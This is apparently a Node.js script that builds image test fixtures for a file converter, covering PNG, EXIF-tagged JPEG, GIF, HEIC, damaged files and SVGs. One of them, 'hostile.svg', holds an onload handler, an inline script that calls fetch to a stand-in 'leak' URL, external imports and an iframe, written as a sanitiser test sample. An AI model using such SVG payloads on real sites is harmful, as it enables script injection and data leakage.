#!/usr/bin/env node
/**
 * Generates the public image fixtures in ./public from nothing (no third-party photos, no private files).
 * Dev-time only: uses Node, plus macOS `sips` (HEIC/AVIF/BMP), `ffmpeg` (JPEG) and `cwebp` (WebP) when present.
 *
 *   node fixtures/images/make-fixtures.mjs
 *
 * Every image has known corner colours so tests can check orientation, and the GIF is hand-encoded here so its
 * disposal methods are exact. See SOURCES.md for what each file is for.
 */
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { deflateSync } from 'node:zlib';

const here = dirname(fileURLToPath(import.meta.url));
const out = join(here, 'public');
const tmp = mkdtempSync(join(tmpdir(), 'univerter-img-fx-'));
mkdirSync(out, { recursive: true });
const run = (cmd, args) => execFileSync(cmd, args, { stdio: ['ignore', 'ignore', 'pipe'] });

// ---------------------------------------------------------------------------------------------- pixel sources

/** Deterministic PRNG so fixtures are reproducible byte for byte (for the parts we encode ourselves). */
function rng(seed) {
	let s = seed >>> 0;
	return () => ((s = (s * 1664525 + 1013904223) >>> 0) / 2 ** 32);
}

/**
 * A "photo-like" RGB image: smooth sky/ground gradients, soft blobs and grain (so lossy quality settings make a
 * real size difference), with solid 48 px corner markers: TL green, TR blue, BL red, BR yellow.
 */
function photo(w, h, seed = 1) {
	const r = rng(seed);
	const px = new Uint8Array(w * h * 3);
	const blobs = Array.from({ length: 14 }, () => ({ x: r() * w, y: r() * h, rad: 20 + r() * w * 0.18, c: [r() * 255, r() * 255, r() * 255] }));
	for (let y = 0; y < h; y++) {
		for (let x = 0; x < w; x++) {
			const t = y / h;
			let R = t < 0.55 ? 90 + 120 * t : 70 + 60 * (1 - t);
			let G = t < 0.55 ? 150 + 80 * t : 110 + 40 * Math.sin(x / 23);
			let B = t < 0.55 ? 230 - 60 * t : 50 + 20 * Math.cos(y / 17);
			for (const b of blobs) {
				const d = Math.hypot(x - b.x, y - b.y) / b.rad;
				if (d < 1) {
					const a = (1 - d * d) * 0.7;
					R = R * (1 - a) + b.c[0] * a;
					G = G * (1 - a) + b.c[1] * a;
					B = B * (1 - a) + b.c[2] * a;
				}
			}
			const n = (r() - 0.5) * 36;
			const i = (y * w + x) * 3;
			px[i] = clamp(R + n);
			px[i + 1] = clamp(G + n);
			px[i + 2] = clamp(B + n);
		}
	}
	const M = 48;
	fill(px, w, 0, 0, M, M, [0, 200, 0]);
	fill(px, w, w - M, 0, M, M, [0, 0, 230]);
	fill(px, w, 0, h - M, M, M, [230, 0, 0]);
	fill(px, w, w - M, h - M, M, M, [240, 220, 0]);
	return px;
}
const clamp = (v) => (v < 0 ? 0 : v > 255 ? 255 : Math.round(v));
function fill(px, w, x0, y0, fw, fh, c, ch = 3) {
	for (let y = y0; y < y0 + fh; y++) for (let x = x0; x < x0 + fw; x++) for (let k = 0; k < ch; k++) px[(y * w + x) * ch + k] = c[k] ?? 255;
}

// ---------------------------------------------------------------------------------------------- PNG writer

const CRC = new Int32Array(256).map((_, n) => {
	let c = n;
	for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
	return c;
});
function crc32(buf) {
	let c = -1;
	for (const b of buf) c = CRC[(c ^ b) & 0xff] ^ (c >>> 8);
	return (c ^ -1) >>> 0;
}
function chunk(type, data) {
	const b = Buffer.alloc(12 + data.length);
	b.writeUInt32BE(data.length, 0);
	b.write(type, 4, 'latin1');
	Buffer.from(data).copy(b, 8);
	b.writeUInt32BE(crc32(b.subarray(4, 8 + data.length)), 8 + data.length);
	return b;
}
function png(w, h, px, channels, extraChunks = []) {
	const ihdr = Buffer.alloc(13);
	ihdr.writeUInt32BE(w, 0);
	ihdr.writeUInt32BE(h, 4);
	ihdr[8] = 8;
	ihdr[9] = channels === 4 ? 6 : 2;
	const stride = w * channels;
	const raw = Buffer.alloc((stride + 1) * h);
	for (let y = 0; y < h; y++) Buffer.from(px.buffer, px.byteOffset + y * stride, stride).copy(raw, y * (stride + 1) + 1);
	return Buffer.concat([
		Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
		chunk('IHDR', ihdr),
		...extraChunks,
		chunk('IDAT', deflateSync(raw, { level: 9 })),
		chunk('IEND', Buffer.alloc(0))
	]);
}

// ---------------------------------------------------------------------------------------------- EXIF writer

/** Minimal big-endian TIFF/EXIF block: IFD0 (Make, Model, Orientation, DateTime) + Exif IFD + GPS IFD. */
function exifBlock({ orientation }) {
	const entries0 = [];
	const exifEntries = [];
	const gpsEntries = [];
	const ascii = (s) => Buffer.from(s + '\0', 'latin1');
	const rationals = (pairs) => {
		const b = Buffer.alloc(pairs.length * 8);
		pairs.forEach(([n, d], i) => (b.writeUInt32BE(n, i * 8), b.writeUInt32BE(d, i * 8 + 4)));
		return b;
	};
	entries0.push([0x010f, 2, ascii('Univerter')]);
	entries0.push([0x0110, 2, ascii('Fixture Cam 1')]);
	entries0.push([0x0112, 3, orientation]);
	entries0.push([0x0132, 2, ascii('2024:05:01 12:34:56')]);
	exifEntries.push([0x9003, 2, ascii('2024:05:01 12:34:56')]);
	gpsEntries.push([0x0000, 1, Buffer.from([2, 3, 0, 0])]);
	gpsEntries.push([0x0001, 2, ascii('N')]);
	gpsEntries.push([0x0002, 5, rationals([[48, 1], [51, 1], [2400, 100]])]);
	gpsEntries.push([0x0003, 2, ascii('E')]);
	gpsEntries.push([0x0004, 5, rationals([[2, 1], [21, 1], [0, 1]])]);

	// Layout: header(8) | IFD0 | ExifIFD | GPSIFD | data area
	const ifdSize = (n) => 2 + n * 12 + 4;
	const n0 = entries0.length + 2; // + ExifIFD pointer + GPS pointer
	const off0 = 8;
	const offExif = off0 + ifdSize(n0);
	const offGps = offExif + ifdSize(exifEntries.length);
	let dataOff = offGps + ifdSize(gpsEntries.length);
	const parts = [];
	const buf = Buffer.alloc(dataOff + 512);
	buf.write('MM', 0, 'latin1');
	buf.writeUInt16BE(42, 2);
	buf.writeUInt32BE(off0, 4);
	const typeSize = { 1: 1, 2: 1, 3: 2, 4: 4, 5: 8 };
	function writeIfd(at, list) {
		buf.writeUInt16BE(list.length, at);
		list.sort((a, b) => a[0] - b[0]).forEach(([tag, type, value], i) => {
			const e = at + 2 + i * 12;
			buf.writeUInt16BE(tag, e);
			buf.writeUInt16BE(type, e + 2);
			if (typeof value === 'number') {
				buf.writeUInt32BE(1, e + 4);
				if (type === 3) buf.writeUInt16BE(value, e + 8);
				else buf.writeUInt32BE(value, e + 8);
				return;
			}
			buf.writeUInt32BE(value.length / typeSize[type], e + 4);
			if (value.length <= 4) value.copy(buf, e + 8);
			else {
				buf.writeUInt32BE(dataOff, e + 8);
				value.copy(buf, dataOff);
				dataOff += value.length + (value.length & 1);
			}
		});
		buf.writeUInt32BE(0, at + 2 + list.length * 12);
	}
	writeIfd(off0, [...entries0, [0x8769, 4, offExif], [0x8825, 4, offGps]]);
	writeIfd(offExif, exifEntries);
	writeIfd(offGps, gpsEntries);
	parts.push(buf.subarray(0, dataOff));
	return Buffer.concat(parts);
}

/** Replace a JPEG's APP0/APP1 segments with one EXIF APP1 right after SOI. */
function jpegWithExif(jpeg, tiff) {
	const segs = [];
	let p = 2;
	while (p < jpeg.length && jpeg[p] === 0xff && (jpeg[p + 1] === 0xe0 || jpeg[p + 1] === 0xe1)) p += 2 + jpeg.readUInt16BE(p + 2);
	const payload = Buffer.concat([Buffer.from('Exif\0\0', 'latin1'), tiff]);
	const app1 = Buffer.alloc(4);
	app1.writeUInt16BE(0xffe1, 0);
	app1.writeUInt16BE(payload.length + 2, 2);
	segs.push(jpeg.subarray(0, 2), app1, payload, jpeg.subarray(p));
	return Buffer.concat(segs);
}

// ---------------------------------------------------------------------------------------------- GIF writer

function lzwEncode(indices, minCodeSize) {
	const clear = 1 << minCodeSize;
	const eoi = clear + 1;
	const bytes = [];
	let cur = 0;
	let nbits = 0;
	let size = minCodeSize + 1;
	const emit = (code) => {
		cur |= code << nbits;
		nbits += size;
		while (nbits >= 8) {
			bytes.push(cur & 0xff);
			cur >>>= 8;
			nbits -= 8;
		}
	};
	let dict = new Map();
	let next = eoi + 1;
	const reset = () => {
		dict = new Map();
		next = eoi + 1;
		size = minCodeSize + 1;
	};
	emit(clear);
	let prefix = indices[0];
	for (let i = 1; i < indices.length; i++) {
		const k = indices[i];
		const key = prefix * 4096 + k;
		const hit = dict.get(key);
		if (hit !== undefined) {
			prefix = hit;
			continue;
		}
		emit(prefix);
		if (next < 4096) {
			dict.set(key, next++);
			if (next > 1 << size && size < 12) size++;
		} else {
			emit(clear);
			reset();
		}
		prefix = k;
	}
	emit(prefix);
	emit(eoi);
	if (nbits > 0) bytes.push(cur & 0xff);
	return bytes;
}

/** GIF89a with a global palette. frames: { x, y, w, h, idx: number[], disposal, transparent? } */
function gif(W, H, palette, frames) {
	const b = [];
	const u16 = (v) => b.push(v & 0xff, v >> 8);
	b.push(...Buffer.from('GIF89a', 'latin1'));
	u16(W);
	u16(H);
	b.push(0xf0 | 0x07 /* GCT, 256 entries */, 0, 0);
	for (let i = 0; i < 256; i++) b.push(...(palette[i] ?? [0, 0, 0]));
	b.push(0x21, 0xff, 11, ...Buffer.from('NETSCAPE2.0', 'latin1'), 3, 1, 0, 0, 0); // loop forever
	for (const f of frames) {
		const hasT = f.transparent !== undefined;
		b.push(0x21, 0xf9, 4, (f.disposal << 2) | (hasT ? 1 : 0));
		u16(20); // 200 ms
		b.push(hasT ? f.transparent : 0, 0);
		b.push(0x2c);
		u16(f.x);
		u16(f.y);
		u16(f.w);
		u16(f.h);
		b.push(0);
		b.push(8);
		const data = lzwEncode(f.idx, 8);
		for (let i = 0; i < data.length; i += 255) {
			const blk = data.slice(i, i + 255);
			b.push(blk.length, ...blk);
		}
		b.push(0);
	}
	b.push(0x3b);
	return Buffer.from(b);
}

// ---------------------------------------------------------------------------------------------- build

const written = [];
const save = (name, data) => {
	writeFileSync(join(out, name), data);
	written.push(`${name} (${data.length} B)`);
};
const has = (cmd) => {
	try {
		execFileSync('which', [cmd], { stdio: 'ignore' });
		return true;
	} catch {
		return false;
	}
};

// 1. Opaque photo PNG (also the source for WebP/AVIF/HEIC/BMP).
const PW = 640;
const PH = 480;
const photoPx = photo(PW, PH, 7);
const photoPng = png(PW, PH, photoPx, 3);
save('photo.png', photoPng);
const photoPngPath = join(out, 'photo.png');

// 2. JPEG with EXIF orientation 6 + GPS. Stored 800×600; displayed (rotated 90° CW) 600×800 with red top-left.
{
	const W = 800;
	const H = 600;
	const raw = join(tmp, 'rot.rgb');
	writeFileSync(raw, photo(W, H, 3));
	const jpgPath = join(tmp, 'rot.jpg');
	run('ffmpeg', ['-y', '-loglevel', 'error', '-f', 'rawvideo', '-pix_fmt', 'rgb24', '-s', `${W}x${H}`, '-i', raw, '-frames:v', '1', '-q:v', '3', '-pix_fmt', 'yuvj444p', jpgPath]);
	save('photo-exif-orientation6.jpg', jpegWithExif(readFileSync(jpgPath), exifBlock({ orientation: 6 })));
	// Same photo, upright, with EXIF+GPS (orientation 1): used by sips to make an EXIF-carrying HEIC.
	const upright = join(tmp, 'upright.jpg');
	writeFileSync(raw, photoPx);
	run('ffmpeg', ['-y', '-loglevel', 'error', '-f', 'rawvideo', '-pix_fmt', 'rgb24', '-s', `${PW}x${PH}`, '-i', raw, '-frames:v', '1', '-q:v', '3', '-pix_fmt', 'yuvj444p', upright]);
	const uprightExif = jpegWithExif(readFileSync(upright), exifBlock({ orientation: 1 }));
	save('photo-exif-gps.jpg', uprightExif);
}

// 3. Transparent PNG, 256×256: transparent background, opaque red disc, 50% blue band, opaque green 32 px TR corner.
{
	const S = 256;
	const px = new Uint8Array(S * S * 4);
	for (let y = 0; y < S; y++)
		for (let x = 0; x < S; x++) {
			const i = (y * S + x) * 4;
			if (Math.hypot(x - 128, y - 128) < 80) px.set([220, 20, 20, 255], i);
			if (y >= 200 && y < 232) px.set([20, 40, 220, 128], i);
		}
	fill(px, S, S - 32, 0, 32, 32, [0, 200, 0, 255], 4);
	save('transparent.png', png(S, S, px, 4));
}

// 4. WebP (lossy photo + lossy with alpha).
if (has('cwebp')) {
	run('cwebp', ['-quiet', '-q', '80', photoPngPath, '-o', join(out, 'photo.webp')]);
	run('cwebp', ['-quiet', '-q', '85', '-alpha_q', '100', join(out, 'transparent.png'), '-o', join(out, 'transparent.webp')]);
	written.push('photo.webp', 'transparent.webp');
}

// 5. AVIF, HEIC (single image), HEIC from the EXIF/GPS JPEG, HEICS (image sequence → unsupported), BMP via sips.
if (has('sips')) {
	run('sips', ['-s', 'format', 'avif', '-s', 'formatOptions', '60', photoPngPath, '--out', join(out, 'photo.avif')]);
	run('sips', ['-s', 'format', 'heic', '-s', 'formatOptions', '60', photoPngPath, '--out', join(out, 'photo.heic')]);
	run('sips', ['-s', 'format', 'heic', '-s', 'formatOptions', '60', join(out, 'photo-exif-orientation6.jpg'), '--out', join(out, 'photo-exif-orientation6.heic')]);
	run('sips', ['-s', 'format', 'bmp', photoPngPath, '--out', join(out, 'photo.bmp')]);
	written.push('photo.avif', 'photo.heic', 'photo-exif-orientation6.heic', 'photo.bmp');
	// HEIF image sequence (moov track) that also has a primary still image: we convert the still.
	const seq = join(tmp, 'seq.heics');
	run('sips', ['-s', 'format', 'heics', '-s', 'formatOptions', '40', join(out, 'transparent.png'), '--out', seq]);
	const seqBytes = readFileSync(seq);
	save('sequence-with-still.heic', seqBytes);
	// The same file with its 'meta' box renamed to 'free': only the sequence is left, which we report as unsupported.
	const metaAt = seqBytes.indexOf('meta', 0, 'latin1');
	const seqOnly = Buffer.from(seqBytes);
	seqOnly.write('free', metaAt, 'latin1');
	save('sequence-only.heic', seqOnly);
}

// 6. Animated GIF, 64×48, 6 frames, every disposal method. Expected composited frames are listed in SOURCES.md.
{
	const pal = [];
	pal[0] = [128, 128, 128]; // gray background
	pal[1] = [255, 0, 0];
	pal[2] = [0, 255, 0];
	pal[3] = [0, 0, 255];
	pal[4] = [255, 255, 0];
	pal[5] = [255, 0, 255];
	pal[6] = [0, 0, 0]; // transparent index in frame 4
	const sq = (x, y, c, disposal, extra = {}) => ({ x, y, w: 8, h: 8, idx: new Array(64).fill(c), disposal, ...extra });
	const holey = sq(4, 24, 4, 0, { transparent: 6 });
	for (let i = 0; i < 64; i++) if ((i >> 3) < 4 && (i & 7) < 4) holey.idx[i] = 6; // top-left 4×4 of the yellow square is transparent
	const frames = [
		{ x: 0, y: 0, w: 64, h: 48, idx: new Array(64 * 48).fill(0), disposal: 1 },
		sq(4, 4, 1, 1), // red stays
		sq(20, 4, 2, 2), // green, then restored to background (transparent)
		sq(36, 4, 3, 3), // blue, then restored to the previous frame
		holey, // yellow with a transparent corner, disposal unspecified (keep)
		sq(20, 24, 5, 1) // magenta
	];
	save('animated.gif', gif(64, 48, pal, frames));
}

// 7. SVGs: a normal drawing (text + gradient), a hostile one (script, event handler, external refs), a broken one.
save(
	'drawing.svg',
	Buffer.from(`<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100" viewBox="0 0 200 100">
  <defs>
    <linearGradient id="g" x1="0" y1="0" x2="1" y2="0">
      <stop offset="0" stop-color="#ff0000"/>
      <stop offset="1" stop-color="#0000ff"/>
    </linearGradient>
  </defs>
  <rect x="0" y="0" width="200" height="60" fill="url(#g)"/>
  <rect x="180" y="80" width="20" height="20" fill="#00c800"/>
  <text x="10" y="88" font-family="sans-serif" font-size="20" fill="#000">Univerter</text>
</svg>
`)
);
save(
	'hostile.svg',
	Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100" onload="globalThis.__svgPwned = 1">
  <style>@import url("https://example.invalid/evil.css"); rect { fill: #00c800; }</style>
  <script>globalThis.__svgPwned = 2; fetch("https://example.invalid/leak");</script>
  <rect width="100" height="100"/>
  <image href="https://example.invalid/tracker.png" width="10" height="10"/>
  <image xlink:href="http://example.invalid/tracker2.png" x="20" width="10" height="10"/>
  <foreignObject width="100" height="100"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://example.invalid/"></iframe></foreignObject>
</svg>
`)
);
save('broken.svg', Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"</svg>`));

// 8. Damaged files: a PNG cut off mid-IDAT and a JPEG whose scan data is noise.
save('damaged-truncated.png', photoPng.subarray(0, Math.floor(photoPng.length * 0.4)));
{
	const r = rng(99);
	const head = readFileSync(join(out, 'photo-exif-gps.jpg')).subarray(0, 40);
	const noise = Buffer.from(Array.from({ length: 4000 }, () => Math.floor(r() * 256)));
	save('damaged.jpg', Buffer.concat([head, noise]));
}

rmSync(tmp, { recursive: true, force: true });
console.log(written.join('\n'));
